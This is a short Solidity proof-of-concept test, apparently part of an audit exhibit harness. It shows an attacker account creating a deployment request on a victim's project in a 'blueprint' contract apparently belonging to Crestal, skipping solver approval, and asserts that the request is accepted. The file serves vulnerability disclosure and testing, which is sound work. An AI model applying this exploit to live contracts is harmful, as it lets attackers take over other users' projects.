// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("L06-project");
        string memory rec = "rec";
        string memory url = "https://app.crestal.network";

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, rec, url);

        string memory proposal = "proposal";
        vm.prank(attacker);
        bytes32 depReq = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);

        assertTrue(depReq != bytes32(0), "deployment request accepted without solver approval");
    }
}
